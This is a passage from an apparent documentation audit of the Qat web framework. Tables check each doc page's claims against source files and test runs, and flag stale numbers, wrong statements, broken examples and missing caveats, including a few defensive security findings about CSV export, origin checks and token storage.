| "the few project settings are keys of `package.json#qat`" — table of 7 keys (compress.md:618-629) | `packages/toolchain/src/api.js:601` writes and reads `package.json#qat.api = { source, out }` (`qat --help`: "Recorded in package.json#qat.api") | MISSING-LIMIT | `api` key absent from the table |
| "Phase 9's `@qat/policy` supplies the same mechanism from `can()` instead of route annotations" (compress.md:719) | `compress.js:82-83` uses policy.json only for `QX-POLICY-UNKNOWN` diagnostics; audience builds cut only by `page(…, { audience })` (`qat --help`: "--audience <name> … page(p, { audience })") | WRONG | no build is split by `can()`; @qat/policy is a runtime check (`packages/policy/src/index.ts:36`) plus `qat check --policy` |
| "`qat/i18n` will be the first-party one" helper (compress.md:734) | `qat/i18n` is exported (`packages/qat/package.json` `./i18n`; `src/i18n.ts`: `t`, `locale`, `setLocale`, `ready`), size-gated at 600 B | STALE | written as future; it ships |
| "The first-party packages will declare theirs … when they exist: `qat/i18n`, … `plural(n, 'cart.items')`" (compress.md:791-795) | `qat/i18n` exists and no package has a `qat.shake.json`; there is no `plural()` export (ICU plural compiled from messages, `i18n.ts:17`) | STALE | names an API (`plural`) that does not exist |
| Streaming output deferred, no `--stream` (compress.md:262-267) | not in COMMANDS.compress | OK | correctly marked as not built |
| Second build "0.07 s" / incremental cache in `node_modules/.qat/compress/` (compress.md:29,195) | rebuild printed "in 0.15 s … report: no change from the last build" | OK | machine-dependent; behaviour as documented |
## docs/datagrid.md

Non-OK: 3

| claim | where in code | verdict | note |
|---|---|---|---|
| Option sizes: reorder 633, pin 314, visibility 324, group 834, facets 801, multiSort 667, density 336, format 303, csv 602 B (:36-44) | `node scripts/size/grid-options.mjs` | OK | All nine numbers match exactly. |
| "The core is 3.0 kB of its 5 kB" (:46) | scripts/size/ui.mjs: `DataGrid own 3009 B / 5000 B` | OK | |
| Option functions and signatures: `reorder()`, `pin({ left, right })`, `visibility({ hidden })`, `group({ by, aggregate })` with sum/count/avg/min/max, `facets({ columns })`, `multiSort()`, `density()`, `csv({ filename })`, `currency('AZN')` (:9-44) | ui/components/grid/*.ts exports | OK | The orders.qx example compiles without diagnostics. |
| Density "44 px rows or 36" (:42) | grid/density.ts:2 | OK | |
| "give an option a signal the app keeps … `visibility({ hidden: prefs.hidden })`" (:53-54) | grid/visibility.ts:9-12 calls `hidden()`; in `.qx`, `prefs.hidden` compiles to `u(prefs).hidden`, the value | BROKEN-EXAMPLE | Repro (scratch-D/ex/vis.qx → `visibility({ hidden: u(prefs).hidden })`; scratch-D/vis-store.mjs → `u(prefs).hidden is an array (the value)`, and `hidden()` → `TypeError: h is not a function`). This works only in a `.ts`/`.js` module, where `prefs.hidden` is the signal. The page does not say which. |
| CSV: "A value a spreadsheet would run as a formula (`=`, `+`, `-`, `@`) is written as text" (:57-58) | grid/csv.ts:10 `/^[=+\-@\t\r]/.test(s) ? "'" + s : s` | MISSING-LIMIT | Every negative number (`-12.50`, a refund) is exported as `'-12.50`, i.e. as text. Spreadsheets will not sum it. |
| TanStack Table 9.3.1 feature comparison (:62-89) | no TanStack Table in the repo | UNVERIFIABLE | |
## docs/debug.md

Non-OK: 5 (WRONG 1, STALE 4; UNVERIFIABLE 2)

| claim | where in code | verdict | note |
|---|---|---|---|
| debug.md:18, 85 `examples/shop/bugs/cart-checkout.json`, recorded by `bugs/record.mjs` | examples/shop/bugs/ | OK | Both exist. |
| debug.md:88-95 the step table (8 steps: input `input.qty` → `Detail.qty = 2`, …, submit with async writes `cart.items = []`, `router = /done`) | cart-checkout.json `sequence.steps` | OK | All 8 steps, targets, handlers and writes match (`async: true` on step 8). |
| debug.md:97-99 start state holds the two route loads and "the keyed reviews load" | cart-checkout.json `sequence.start.loads` | STALE | It holds two keyed loads: `["reviews","1"]` and `["stock","1"]` (the live stock load). Route loads `layout:/products` and `/products/:id` are there as stated. |
| debug.md:57 `report()` = snapshot + last 50 errors + user agent + action log | packages/devtools/src/index.ts:9, 105 | OK | |
| debug.md:64-77 Download button in `src/dev/report-button.js`, loaded from `main.js` under `import.meta.env.DEV` | examples/shop/src/main.js:12 | OK | Line matches the doc verbatim. |
| debug.md:120-125 `--to-test` → `tests/replay/cart-checkout.spec.ts`; `qat repro` → `tests/repro/1.test.ts`; both start with `REVIEW:` | toolchain/src/replay.js:64, 216, 248, 257 | OK | |
| debug.md:129 the generated assertion `toHaveText("Cart (0)")` | — | UNVERIFIABLE | Needs a browser run. |
| debug.md:137-138 `packages/toolchain/test/devtools-shop.test.ts`, `devtools-build.test.ts` | packages/toolchain/test/ | OK | Both exist. |
| debug.md:179-207 the cost table (per event 0.078 / 0.134 / … / 0.278 ms) | benchmarks/devtools/results/phase-8.json vs phase-8-d216-after.json | STALE | The table is `phase-8.json` (before the D216 change). The repo has a later run, `phase-8-d216-after.json`, with lower numbers (shop: 0.059 / 0.097 / 0.106 / 0.109 ms; heavy `@qat/devtools` 0.226 ms, not 0.265). |
| debug.md:217-223 "The hot spot is `selector()` … when the event begins (`begin()`) … reported here, not changed: computing the selector only when … logged, or caching it per element, would remove most of it" | packages/devtools/src/index.ts:396-402, 475, 664-665, 690 | STALE | That fix is done: at `begin` only the target's own part is taken (`selector(t, true)`, :690); the full selector is taken when the log is first read (`targetOf`, :665). The page still says it is not changed. |
| debug.md:227-230 "the dev client still queues every registration … nothing ever reads the queue: 1,420 entries … growing with every component instance. … it is a leak" | packages/toolchain/src/client/hmr.js:64-87 | STALE | Fixed: the queue is capped at 10 000 entries and dropped on the first tick after `load` when nothing attached (`__qat_dev_reg = false`, registrations stop). |
| debug.md:233-234 `run.mjs --runs 7 --label phase-8`, `profile.mjs package` | benchmarks/devtools/run.mjs:30-44; profile.mjs:9 | OK | Flags and positional exist. |
| debug.md:244-247 Windows status | — | UNVERIFIABLE | CI claims; not checkable locally. |
| debug.md:254-255 `check --json` envelope, `--json=0` with a deprecation notice | toolchain/src/cli.js:708 | OK | Ran: v1 envelope; `--json=0` prints the bare array and the stderr notice naming `check-json-envelope` in the ledger. `readManifest(v0, 'check')` from `@qat/schemas` returns the v1 shape (ran). |
| debug.md:258-259 "every JSON output of Qat carries … `$schema` plus `version: 1`, no separate `schema` field" | toolchain/src/explore.js:183, 239; impact.js:66; cli.js:69, 490 | WRONG | `qat check --explore --json` and `qat check --impact --json` print `{ schema: 1, … }` with no `$schema`/`version` — and testing.md:204, 288 and `qat --help` document exactly that. Only `check`, `explain`, `unused`, `policy` go through `stamp()`. |
| debug.md:262 `@qat/toolchain/upgrade-ledger.json` | packages/toolchain/package.json `files` | OK | Shipped (no `exports`, so the path resolves). |
## docs/dev.md

Non-OK: 2

`qat init` was run into `scratch-B/init-app` and used for `qat env`, `qat check --json`, `qat upgrade --dry`. Cold start measured in `scratch-B/devstart.mjs`. Prettier output checked in `scratch-B/prettier.mjs`.

| claim | where in code | verdict | note |
|---|---|---|---|
| L13-16 `npm create qat` runs `qat init` from its own toolchain, prints `cd my-app`, `npm install`, `npm run dev`; `-- --shell`, `-- --remote payments` | `packages/create-qat/src/index.js:4,30-52` | OK | `create-qat` rejects any other flag (`--template`, `--agents`: "unknown option"); the page doesn't say so |
| L26-27 `qat init` writes package.json, index.html, src/main.js, src/routes.js, two pages, a stylesheet, AGENTS.md + CLAUDE.md | init-app: those files plus `.gitignore` and `public/favicon.svg`; pages `home.qx`, `404.qx`; `src/global.css` | OK | |
| L41-57 `qat upgrade` with the ledger, `--dry`, `--json` (upgrade v1), `--from` | `qat upgrade init-app --dry --from 0.8.0` lists 3 codemods; `--json` `$schema …/upgrade/v1.json`; `packages/toolchain/upgrade-ledger.json` | OK | |
| L59-63 `surface.json`, `surface-types.json` | `packages/toolchain/surface.json`, `surface-types.json` | OK | |
| L86-87, L93-98 caches `node_modules/.qat/deps` (per lockfile), `.qat/transform`, `--force`, `.qat/dev-cert` (openssl), worker threads | `modules.js:3,144`; `transform.js:140-146`; `dev.js:421-436`; `compile-pool.js:29` | OK | `--https` and `--force` are accepted (`cli.js:196`) but not in `qat --help` |
| L106 "Cold start on examples/shop: about 15 ms (the target is under 100 ms)" | `scratch-B/devstart.mjs`: first `dev()` in a process `ready` 43.7 ms (later in-process starts 4-6 ms); `ci.budgets.json` `dev.cold-start.shop-ms` calibrated medians linux 46-61 ms, win32 59-116 ms | STALE | 15 ms is a best-machine number; CI's own medians are 3-4× that, and the Windows median max (116 ms) is over the "< 100 ms" target the line cites |
| L110 HMR "4–18 ms from the file write to the DOM" | `ci.budgets.json` `dev.hmr-component.server-ms` measures only the server side (2.1 / 2.6 ms) | UNVERIFIABLE | no gate covers write→DOM |
| L113-123 HMR table: reload for `index.html`, `.env*`, `package.json`, `qat.federate.js`, with the reason in the overlay | `toolchain/src/hmr.js:10,21-25` | OK | |
| L165-170 `QX-RESOURCE-GROWTH` console line format | `devtools-panel/src/agent.js:264-293` (`${code} ${file}:${line} ${message}`, 3 rises) | OK | only active with the devtools agent (`if (!K) return`), which fits the "Devtools" section it sits in |
| L174-183 Clock example | compiles, 0 diagnostics | OK | |
| L195-203 `lastWriter, patch, report, restore, snapshot` from `@qat/devtools` | `packages/devtools/src/index.ts:675,982,1064,927,791` | OK | |
| L203, L206-211 report = last 50 errors; action log 200 entries / 64 kB; async window 30 s; `configure({ async })`; route loads newest 20 | `devtools/src/index.ts:385-386,428,436,720,1066,592` | OK | |
| L243 env precedence; L349-357 `qat env --mode production --build` output | `qat env init-app --mode production --build` prints the precedence line and the 7 rows exactly as documented (column widths differ) | OK | |
| L264-267 `QX-ENV-PRIVATE`, `QX-ENV-UNKNOWN` | `qat check init-app --json`: both reported as errors on `envtest.qx` | OK | |
| L289 `QatEnvError`; L334 bootstrap only for apps with runtime variables | `toolchain/src/env.js:93-98` | OK | |
| L367-368 `--json` shape `{ $schema, version, diagnostics: [{ file, line, col, code, severity, message, fix? }] }` | actual output `$schema: …/check/v1.json`, `version: 1`; entries also carry `action` (a hint string) | OK | `action` isn't in the documented shape |
| L370-371 `--json=0` until 0.10.0 with a stderr notice; `readManifest(json, 'check')` | stderr: `qat check --json=0: the v0 array is deprecated and removed in 0.10.0 …`; `packages/schemas/src/index.d.ts:45` | OK | |
| L388 `QX-TS7-NO-PLUGIN` info | present in 3 source files (`grep`) | OK | |
| L428-436 render-mode codes `QX-SERVER-DOM`, `-INTERACTIVE`, `-GLOBAL`, `QX-SYNC-STATIC`, `QX-SCENARIO-STATIC`, `QX-CACHE-LEAK`, `QX-ROUTE-MODE` | all present in `packages/*/src` | OK | |
| L443-444 `// qat-ignore CODE`, `package.json#qat.lint` `"server-dom": "off"` | `compiler/src/diagnostics.ts:186`; `check.ts:18`; `a11y.ts:16-17` | OK | |
| L449 setting `qat.inlayHints.tsx` | `packages/vscode/package.json:111`; `language/src/service.ts:108` | OK | |
| L457-460 `qat explain <file> [component]` | `qat explain scratch-B/opt.qx` prints state/derived/prop readers and handlers apart | OK | |
| L467-468 dev keeps `.qat/graph.json` | `dev.js:150,413`; `program-graph.js:5-6` | OK | |
| L471-473 `qat mcp` tools `check`, `compile`, `explain`, `migrate_audit`, `docs_search` | `toolchain/src/mcp.js:73-77` | OK | |
| L494-497 plugin hooks `apply, enforce, config, configResolved, configureServer, resolveId, load, transform` (filters), `transformIndexHtml`, `this.addWatchFile` | all appear in `toolchain/src/plugins.js` | OK | |
| L522-552 Prettier example is the plugin's output; a short block stays inline | `scratch-B/prettier.mjs`: the docs example is a fixed point of `@qat/prettier-plugin`; `item{if (n !== 1)}s{/if}` stays on one line (the `<p>` around it is broken out as Prettier does for any JSX) | OK | |
| L561-566 `qat.configs.recommended` | `packages/eslint-plugin/src/index.ts:161-171` | OK | |
| L569 "the plugin's README explains why" | `packages/eslint-plugin/README.md` exists | OK | |
## docs/events.md

Non-OK: 0

| claim | where in code | verdict | note |
|---|---|---|---|
| "Every helper together costs 397 B over the core" (:6-7) | scripts/size/over-core.mjs → "qat/events (every helper used): 397 B over the core (limit 400 B)" | OK | |
| Modifiers compile inline: `\|prevent`, `\|key:Ctrl+K` (exact modifiers), `\|debounce:300`, `\|throttle:100\|passive` (:11-31) | compiled scratch-D/ex/events-b1.qx | OK | `\|key:Ctrl+K` compiles to `e.key.toLowerCase()=="k" && e.ctrlKey && !e.shiftKey && !e.altKey && !e.metaKey`. `\|key:Space` compiles to `e.key == " "`. |
| Throttle: "the first at once, the last one kept" (:28) | qat/src/on.ts:44-55 (`debounce(f, ms, 1)`) | OK | |
| `\|debounce` alone is an error with the fix-it `\|debounce:300`; debounce+throttle is an error; `\|prevent` on an event-signal is an error; a bad key is an error (:33-37, :124-125) | QX-MODIFIER-PARAM (fix: "write \|debounce:300"), QX-MODIFIER-CONFLICT, QX-EVENT-SIGNAL, QX-MODIFIER-VALUE | OK | Repro scratch-D/ex/ev-errors.qx. |
| QX-EVENT-UNDEBOUNCED / QX-EVENT-UNTHROTTLED with fix-its (:45-48) | same repro: fixes "add \|debounce:300", "add \|throttle:100" | OK | |
| `(e, el, value)`: `valueAsNumber` for a number input, the element bound by the compiler (:68-74) | events-b2.qx output `(e, _input$1, _input$1.valueAsNumber)` | OK | |
| Gestures: long 500 ms, swipe > 30 px along the axis, doubletap 300 ms, drag `{dx,dy,phase,event}` with capture (:95-102) | on.ts:62-88; events-b3.qx output | OK | |
| Events as signals: `on:scroll\|throttle:100(window, map)`, third arg, `undefined` before the first (:110-125) | events-b4.qx output (`_on$` → `listen`), on.ts:96-100 | OK | |
| `watch(x, fn, { debounce: 300 })` (:38) | compiles to `watch` from `qat/schedule` with the options | OK | |
| React names `onClick`/`onDoubleClick` → `on:click`/`on:dblclick` (:141-142) | compiled ev-react.qx | OK | |
| `.tsx`: `import { state, withModifiers } from 'qat'` is removed; `listen` kept from qat/events (:155-163) | events-b6.tsx output imports only `attr, on, signal, template` and `debounce, listen` | OK | The macro imports do not reach the runtime `qat`, which exports neither. |
| Dev warning for two mounted handlers of one `\|key:` (:105-106) | compiler/src/jsx.ts:988 | OK | Not exercised at run time. |
## docs/federation.md

Non-OK: 3

`qat federate examples/federation/payments --out scratch-B/fed-payments` was run to compare `qat.json` with the page.

| claim | where in code | verdict | note |
|---|---|---|---|
| L11-27 remote `qat.federate.js` and a route table with `load: ({ params }) => …` | `packages/router/src/index.ts:10,37` (`load?: (args: LoadArgs)`, `({ params }) => api.user(params.id)`) | OK | |
| L33-46 `qat federate` writes exposes, `assets/shared/`, `qat.json` with `name, framework, exposes, shared{version, imports}` | `fed-payments/qat.json`: keys `$schema, version, name, framework, exposes, shared, uses, env, build`; `assets/shared/qat-*.js` | OK | the sample omits `$schema`/`version`/`uses`/`build`, which are all present; with a server entry `exposes['./routes']` is an object `{ client, server, fragment, modules }` (matches L313-314) |
| L60-78 `remote(name, path)`, `expose(name, path)`, `federate()` | `packages/federate/src/index.ts:15,51,60` | OK | |
| L109-115 `ShellEnv`, `ShellEnvValues` from `@qat/federate` | `index.ts:22,24` | OK | |
| L121 a remote can't have runtime variables, compress says so | `toolchain/src/federation.js:37` throws `a remote cannot have runtime variables` | OK | |
| L122-124 `QX-FEDERATION-ENV` error | `federation.js:338` | OK | |
| L128-132 singletons; caret below 1.0; message `qat must have one major version, found …` | `federate/src/boot.ts` `major()` (`0.minor` below 1.0), message at `boot.ts:199` | OK | the real message is prefixed `qat federation:` and ends `The app was not started.` |
| L144-153 `uses` in `qat.json`; `checkUnits`; unit message | `fed-payments/qat.json` `uses: ['context','events.delegated:click','schedule']`; `boot.ts:217,225` | OK | `checkUnits` is exported from `@qat/federate/boot`, not from `@qat/federate` (the page only describes the boot calling it) |
| L243 `@qat/bridge-vue` ≈ 0.8 kB | `packages/bridge-vue/dist/min/index.js` gzip 766 B (`scratch-B/gz.mjs`) | OK | |
| L262, L266-268 "Angular 366.86 kB gzip … includes its JIT compiler (163 kB), until its AOT build" | `toolchain/src/federation-bridged.js:21,279,314,327` builds the shared Angular runtime with `angularAot`/`angularAotPlugin`; `angular-aot.js:1-10,21-24` resolves `@angular/compiler` to an empty module and sets `ngJitMode: false` | STALE | AOT already ships for federated Angular remotes, so the JIT-inclusive 367 kB figure and the sample `--analyze` line are out of date (and the build now needs `@angular/compiler-cli`, `angular-aot.js:55`, not mentioned) |
| L219 zoneless Angular remote "about 37 kB gzip"; L261 "Vue 52.52 kB" | needs Angular/Vue installs and a build | UNVERIFIABLE | |
| L278-281 `QX-FEDERATION-SSR` for `ssr: 'import'` on a bridged remote | `federation.js:340` | OK | |
| L306-307, L325 `remote(…, { ssr: 'import' \| 'fragment', timeout })`, default 1000 ms | `federate/src/index.ts:38-49` | OK | |
| L313-323 server entry `server/routes-<hash>.mjs`, fragment server `dist/server/entry.mjs` | `fed-payments/server/{entry.mjs, routes-VP2OoWQo.mjs}`; `qat.json` `exposes['./routes'].server`, `.fragment: '__qat/fragment'` | OK | |
| L348-389 `@qat/federate/live`; `pin`; `__qat.explain('remotes')` states running/waiting/switched/kept/pinned | `federate/src/live.ts:23,37,68-69`; `boot.ts` `FederateOptions.pin` | OK | |
| L427-444 `?__qat_override=<token>&__qat_remote=…`, `?__qat_override=off`, localStorage | `boot.ts` `FederateOptions.overrides` doc comment | OK | |
| L432 `qat.federate.js` may export a function `({ env }) => ({…})` | `examples/federation` uses it; boot code `federation.js:254` | OK | |
| L448-452 `examples/federation`: `pnpm e2e` runs `playwright.config.js` then `playwright.dev.config.js`; `e2e/ssr.spec.js` | `examples/federation/package.json` `e2e`; files present | OK | |
| L126 "(B7)", L267 "(B1)", L407 "B10 keys" | — | STALE | internal phase/task labels in user docs, meaningless to a reader |
## docs/form.md

Non-OK: 4

| claim | where in code | verdict | note |
|---|---|---|---|
| `f.field(name)` sets `type`, `name`, `required`, min/max/step, minlength/maxlength, pattern, and syncs values both ways (numbers, booleans) (:30-32) | form/src/index.ts:124-146 | OK | Repro (scratch-D/form.mjs) → `attrs set: email email true`. `type` is set only when the element has none. |
| Messages per validity flag, else the browser's (:33-36) | index.ts:103-110 | OK | |
| `f.submit(handler)`: prevents the default, shows errors, focuses the first invalid field, ignores a second submit while pending, passes plain values (:40-44) | index.ts:159-172 | OK | |
| Without JS: `action="…?qat-form=0"`, 422 when invalid, 303 PRG, `navigate` = 303 (:84-100) | server/src/form.ts:7-18, :231, :251-262 | OK | `packages/server/test/form-validity.cases.js` exists. |
| Sizes: core 1.21 kB, offline adds ~0.94 kB (:118, :172) | size-limit: @qat/form 1204 B; form+offline 2141 B (Δ 937 B) | OK | |
| Offline: `action`, `method` (POST), `headers`, `offline`, `name` = `${method} ${action}`, `queue`, 409 → `f.error`, `status: 0` without offline (:152-170) | form/src/offline.ts:43-63, :118-160 | OK | Examples signup.qx, apply.qx and contact.qx compile (signup and contact get `QX-A11Y-LABEL` warnings). |
| "A field's error shows once it was blurred or a submit was attempted; the element gets `aria-invalid`" (:36-37) | index.ts:112 sets `aria-invalid` on every check, whether or not the error is shown | MISSING-LIMIT | Repro: a `required` email field, just mounted → `errors.email = ""`, `aria-invalid = "true"`. Screen readers hear "invalid" before the user has typed. |
| "`validate(value, values)` … return a message or `false` when invalid" (:38-39) | index.ts:104, :109 | MISSING-LIMIT | Returning `false` shows the literal message `"invalid"` (repro: `errors.again === "invalid"`) unless the schema gives a `message`. |
| "A post from another site (its `Origin` is not the page's) is refused with 403" (:101) | server/src/form.ts:254-255 | MISSING-LIMIT | A post with no `Origin` header, or with `Origin: null`, is accepted. |
| Offline queue "waits in IndexedDB" (:122-124) | offline.ts:139 (`headers` stored in the queued item) | MISSING-LIMIT | The request's `headers`, including an `Authorization` token, are written to IndexedDB in the clear and replayed later, possibly after the token expired. This deserves a caveat (compare docs/secrets.md). |
## docs/graph.md

Non-OK: 1

| claim | where in code | verdict | note |
|---|---|---|---|
| `qat graph` reads dist/graph.json, else .qat/graph.json, else builds the graph from source (:128-129) | toolchain/src/graph-cli.js; run on examples/shop | OK | Output `(made from the source): 334 nodes, 295 edges` with counts by kind. |
| `--signal cart.items`, `--component Cart`, `--route /checkout --mermaid` (:121-125) | run on examples/shop | OK | Readers/writers listed (`reads src/pages/cart.tsx#Cart.{for} → src/stores/cart.js#cart.items`). The Mermaid output starts `graph LR`. |
| Edge kinds reads/writes/calls/renders/catches/imports/emits/provides/chunk (:22-32) | graph/src/index.d.ts:3 `EdgeKind` | OK | |
| Ids like `src/stores/cart.js#cart.items`, `Cart.on:click<button>`, `Cart.{if}` (:60-70) | shop graph output (`src/pages/cart.tsx#Cart.on:click<button>`, `#Cart.{if}`) | OK | |
| Value domains: load `idle\|pending\|ready\|error`, form `pristine\|dirty\|submitting\|submitted\|invalid`, `['null','non-null']`, `'opaque'` (:43-46) | compiler/src/program.ts:137-139, :386 | OK | |
| `@qat/graph`: `readGraph(json, { validate })`, `readers`, `writers`, `reach`, `find`, `diff`, `merge` (:133-147) | graph/src/index.d.ts:21-55 | OK | |
| `graph/index.json` is `no-cache`; hashed parts are `immutable` in `qat preview` (:97-102) | toolchain/src/preview.js:116 | OK | |
| A route slice is "At most 2 kB gzipped" (:86) | toolchain/src/program-graph.js:749 `gzipSize` is defined and never called; no test uses it | UNVERIFIABLE | Nothing enforces or measures the 2 kB bound, so a route with a large chunk set can exceed it silently. |
## docs/head.md

Non-OK: 2

Both examples were compiled and run in happy-dom against `packages/head/dist` (scratch-A/head.mjs, head2.mjs).

| claim | where in code | verdict | note |
|---|---|---|---|
| Elements move into `document.head` and stay reactive (head.md:21) | `packages/head/src/index.ts:29-44`; run: title went `Mug · Shop` → `Cup · Shop` on a data change | OK | |
| One `title`; latest mounted wins; unmounting restores index.html's own (head.md:22-24) | `keyOf`/`refresh`, `index.ts:12-27`; run: index `<title>Docs</title>` restored after unmount | OK | restore happens in a microtask (`queueMicrotask(refresh)`), not synchronously on unmount |
| `{if}` inside `<Head>` chooses once; attributes stay reactive (head.md:28-30) | run of doc.qx: canonical stayed `/docs` after `slug` changed to `guide`; title updated | OK | multiple roots (`<Head>` + `<article>`) compile; `QX-HTML` warning on `innerHTML={data.html}` as documented in security.md |
| Dedup: `link` by `rel` + `href`, "the most recently mounted `<Head>` wins — a page's over its layout's" (head.md:22-24), shown with `<link rel="canonical">` (head.md:13) | `index.ts:13` key is `rel + href` | MISSING-LIMIT | two canonicals with different `href` never dedupe: with index.html's `<link rel="canonical" href="https://shop.example/">`, mounting Product leaves both `…/` and `…/p/1` in `<head>` (run output). The page's example therefore produces duplicate canonical links; the doc should say `link` only dedupes identical rel+href (or the key should be `rel` for canonical) |
| Server-rendered winners resumed by the browser's `<Head>` (head.md:26-27) | `@qat/server/head` export exists | UNVERIFIABLE | not run |
## docs/load.md

Non-OK: 7 (WRONG 1, BROKEN-EXAMPLE 1, MISSING-LIMIT 3, STALE 2; UNVERIFIABLE 1)

Run: `reports/14-d/docs-audit/scratch-C/load-examples.mjs` (user.qx, orders.qx, dashboard.qx, reviews.qx compiled and mounted in happy-dom), `retry.mjs`, `pages-race.mjs`; sizes from `size-limit --json` (`scratch-C/size.txt`).

| claim | where in code | verdict | note |
|---|---|---|---|
| load.md:5-26 user.qx: refetch when the `id` prop changes, superseded request aborted via `signal`, error is a value | packages/load/src/index.ts:107-136, 166-192 | OK | Ran: id 1→2→3 gives requests `/users/1, /users/2 (aborted), /users/3`, text `Loading…` → `U1` → `U3`. |
| load.md:45-48 `loading` true for the whole of `reload()`; `reload({ clear: true })` clears data; dep refetch sets `loading` only without data | index.ts:114, 208-213 | OK | Ran orders.qx: button `disabled=true` during reload, `2 orders` kept; clear → `0 orders` + `Refreshing…`. |
| load.md:68-78 option table (`key`, `stale` 0, `dedupe` true, `retry` 0 / 300 ms × 2ⁿ, `refetch`, `refetchOnFocus`, `cache`, `then`, `stream`) | index.ts:14-40, 132, 140 | OK | Names and defaults match `LoadOptions`. |
| load.md:68-78 option table is complete | packages/compiler/src/macros.ts:554-559 | MISSING-LIMIT | `live: true` (a server-pushed load, compiled to `qat/live`, needs a key: `QX-LIVE-KEY`) is a load option the table omits; it is only in collaboration.md:167. |
| load.md:98-100 `mutate(fn, commit)`: rejection rolls back and sets `error` | index.ts:214-226 | MISSING-LIMIT | Rollback works (ran reviews.qx: `(1)` → `(2)` → `(1)`), but `mutate` also re-throws the rejection (index.ts:223). The doc's example `post` (load.md:93) does not catch it, so as written it is an unhandled promise rejection on every refused review. |
| load.md:105-117 `pending()` true while any load in the subtree loads | index.ts:236-244 | OK | Ran dashboard.qx: spinner true at 0 ms and 8 ms (feed still loading), false at 23 ms. |
| load.md:121-126 `prefetch(key, fn)` / `invalidate(key)` | index.ts:247-265 | OK | Ran: prefetch resolves with the data. Note: both use the global cache unless a cache is passed (`invalidate(key, cache)`), so on the server / under `provide(LoadCache, …)` they do not reach the per-root cache; the page does not say so (minor). |
| load.md:130-132 `provide(LoadCache, createCache())` | index.ts:89-93, 139 | OK | Exported as documented. |
| load.md:142, 159 `pages(key, (cursor, { signal }) => …)` | packages/load/src/pages.ts:22, 41 | MISSING-LIMIT | Only the first page gets the load's `signal`; every later page is fetched with `{}` (pages.ts:41), so the doc example's `signal` is `undefined` for `next()`/`prev()` and those requests are never aborted (unmount, new key). |
| load.md:162 "A new key (or `reload()`) starts the list again" | pages.ts:29-32, 34-49 | WRONG | A `next()` in flight when the key changes lands in the new key's list. Repro `scratch-C/pages-race.mjs`: key `a` → `next()` → key `b` → output `[ 'b-0', 'a-1' ]` (page 2 of the old key appended after page 1 of the new one). |
| load.md:165, 187, 204 sizes: pages 400 B, optimistic 398 B, retry 389 B | size-limit (package.json `size-limit`) | STALE | Measured: pages 400 B, retry 389 B (both OK), optimistic **380 B** (doc 398 B). |
| load.md:181-187 `optimistic(target, draft, commit)`: exact undo in reverse, conflict → server wins | packages/load/src/optimistic.ts:15-42 | OK | Matches. Conflict check is top-level fields only (`o === target`, optimistic.ts:38); a nested field the draft wrote is merged, not treated as a conflict (not stated; minor). |
| load.md:195 `await retry(() => api.orders.replace({ id, body }), { write: true })() // PUT: retried` | packages/load/src/retry.ts:29 | BROKEN-EXAMPLE | The arrow wrapper has no `.idempotent`, so `may` is false and the PUT is tried once. Repro `scratch-C/retry.mjs`: arrow as documented → `calls = 1`; the operation passed directly (`retry(api.orders.replace, { write: true })`) → `calls = 4`. The comment on line 196 ("POST: tried once") is true for the same wrong reason. |
| load.md:199-204 retry defaults: count 3, delay 300, exponential, jitter half-to-all, `when(err, attempt)` | retry.ts:11-44 | OK | Matches. |
| load.md:226-231 `query()` has load's shape; in `.qx` fields read like a load's | packages/tanstack-query/src/index.ts:51; compiler macros.ts:255-256 | OK | The compiler treats `query` from `@qat/tanstack-query` as load-like. |
| load.md:237 "plus 1.1 kB" (`@qat/tanstack-query`) | size-limit | OK | 1045 B. The "8.8 kB gzip" for query-core is UNVERIFIABLE here (not counted by size-limit). |
| load.md:233 "`load` … it is in the 11 kB" | package.json size-limit "all first-party runtime packages (D3)": limit 15 kB, measured 14 900 B | STALE | The first-party budget the repo enforces is 15 kB, not 11 kB. |
## docs/migrate.md

Non-OK: 3

Runs on a copy of `examples/migrate/react-checkout` under `scratch-B/mig/` (the example itself was not touched).

| claim | where in code | verdict | note |
|---|---|---|---|
| L3-13 `--audit`, `--dry`, `--to qx`, `--json`, default target `.tsx` | `cli.js:207`; `migrate.js:44` `convert(…, { to = 'tsx' })` | OK | |
| L200-220 audit table for react-checkout | `qat migrate <copy> --audit` prints all 17 rows exactly as documented | OK | |
| L237-251 migration report "118 of 122 … (97%), target tsx" and the per-file lines | `qat migrate <copy> --dry` prints the 12 lines and the total exactly | OK | |
| L253 `--to qx`: 118 of 122, 97%; "every converted file compiles with no diagnostics" | `--dry --to qx` → 118 of 122 (97%); after a real `--to qx` run, `qat check --no-types` → `8 files, 0 errors, 0 warnings` | OK | |
| L273-276 left by hand: NavLink ×2, forwardRef, styled interpolation | `--dry` "left by hand, by kind": `2 NavLink, 1 forwardRef, 1 styled interpolation` | OK | |
| L129-130 `--map --json` → `{ schema: 1, components, contexts, slices, proposals }` | `qat migrate examples/migrate/react-checkout --map --json` keys = `schema, components, contexts, slices, proposals`, `schema: 1` | OK | |
| L154-158 map table (42/0/8 25 ms; 99/4/6 104 ms; 187/2/0 120 ms) | `benchmarks/migrate/map-{conduit,hospitalrun,taskcafe}.json` | OK | |
| L193-196 webpack-dashboard: 26 of 29 mapped, SVG rule / SentryWebpackPlugin / `performance` manual, file kept | `qat migrate examples/migrate/webpack-dashboard --config webpack.config.js --dry` → `26 of 29 sections mapped (90%), 3 manual … webpack.config.js kept` | OK | |
| L179 devServer https → `--https` in the dev script | `cli.js:196` `dev` accepts `--https` | OK | `--https` is missing from `qat --help` |
| L230-233 `auditImports([...])` from `@qat/toolchain/src/migrate.js`, pure; browser build `dist/browser/qat-migrate.js` | `migrate.js:1648`; `scratch-B/audit-imports.mjs` returns `react-dom → replaced by qat (render)`, `@mui/material → keep via bridge-react`; `packages/toolchain/dist/browser/qat-migrate.js` exists; `src` is in `files` and the package has no `exports`, so the deep import resolves | OK | |
| L100-111 `--keep-unconverted` islands via `@qat/bridge-react/island`, React 18 `createRoot` / 17 `render` | `packages/bridge-react/src/island.ts:19-29` | OK | |
| L112-119 `--ai` through MCP sampling, with the dictionary + AGENTS.md; `--yes` | `toolchain/src/migrate-ai.js:2-4,57-62,87-91` | OK | |
| L288-303 Angular detected by `@angular/core` or `angular.json`; helpers http/pipes/router/forms/lifecycle/outlet.qx/snack-bar.js | `migrate-angular/cli.js:9-15`; `migrate-angular/index.js:171-172`, helper names grep | OK | |
| L358-367 Angular coverage (620/634 97.8%, 2,740/3,061 89.5%, 2,480/2,581 96.1%; keep-unconverted 98.6/95.6/96.4%, 339/2,419/1,977 bridged) | `benchmarks/migrate/angular-{realworld,ng-matero,jhipster}.json` `constructs/auto/coverage/keepUnconverted` | OK | |
